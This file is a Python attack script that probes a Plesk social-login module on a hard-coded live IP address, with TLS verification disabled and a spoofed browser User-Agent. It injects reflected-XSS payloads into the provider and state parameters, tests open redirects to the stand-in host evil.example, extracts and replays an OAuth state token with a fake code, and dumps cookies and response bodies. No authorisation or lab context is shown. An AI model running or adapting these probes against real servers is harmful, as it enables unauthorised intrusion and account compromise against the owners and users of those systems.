#!/usr/bin/env python3
import ssl, urllib.request, urllib.parse, json, time
IP='51.91.106.131'; PORT=8443
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0'
def req(label, path, method='GET', data=None, hdrs=None, show_body=0):
    url='https://%s:%d%s'%(IP,PORT,path)
    body=urllib.parse.urlencode(data).encode() if data else None
    r=urllib.request.Request(url, data=body, method=method)
    r.add_header('User-Agent',UA)
    for k,v in (hdrs or {}).items(): r.add_header(k,v)
    code=-1; txt=''; hd=None
    try:
        op=urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))
        with op.open(r, timeout=25) as resp:
            code=resp.status; txt=resp.read().decode('utf-8','replace'); hd=resp.headers
    except urllib.error.HTTPError as e:
        code=e.code; txt=e.read().decode('utf-8','replace'); hd=e.headers
    except Exception as e:
        txt='EXC:%s'%e; hd=None
    loc=(hd.get('Location') if hd else None); print('### %s code=%s len=%d loc=%s'%(label,code,len(txt),(loc or '')[:140]))
    if hd:
        for k in ('Set-Cookie','Content-Type','X-Powered-By'):
            v=hd.get(k)
            if v: print('   %s: %s'%(k,v[:200]))
    if show_body and txt and code<400:
        b=txt
        print('   BODY[:%d]:'%show_body, b[:show_body].replace('\n',' '))
    return code,txt
# 1 login.php plain
c1,t1=req('sl-plain','/modules/social-login/public/login.php',show_body=0)
# 2 login.php provider=google full body
c2,t2=req('sl-google','/modules/social-login/public/login.php?provider=google',show_body=0)
print('   has-socialdiv:', 'ext-social-login' in t2, ' len:', len(t2))
if 'ext-social-login' in t2:
    i=t2.find('ext-social-login'); print('   SNIP:', t2[max(0,i-100):i+600].replace('\n',' '))
# 3 provider XSS reflection
c3,t3=req('sl-xss','/modules/social-login/public/login.php?provider='+urllib.parse.quote('<script>alert(1)</script>'))
print('   reflected:', '<script>alert(1)</script>' in t3)
# 4 link.php with params
req('sl-link-url','/modules/social-login/link.php?return_url='+urllib.parse.quote('https://evil.example/x'))
req('sl-link-openredir','/modules/social-login/link.php?returnUrl='+urllib.parse.quote('//evil.example/'))
# 5 unlink
req('sl-unlink','/modules/social-login/unlink.php?return_url='+urllib.parse.quote('//evil.example/'))
# 6 login.php with state from login page to trigger malformed google callback and check redirect-plesk honored
import re
c0,t0=req('sl-start','/modules/social-login/public/login.php?provider=google')
m=re.search(r'state=([^"&]+)',t0) if t0 else None
if m:
    st=m.group(1)
    print('   extracted-state len',len(st))
    req('sl-cb','/modules/social-login/public/login.php?provider=google&state='+st+'&code=4%2F0AbCdEf')
# 7 error reflection: state that forces error, check if error text echoed with our injected content
req('sl-err','/modules/social-login/public/login.php?provider=google&state='+urllib.parse.quote('<b>XSS</b>')+'&code=x')
print('=== END2 ===')
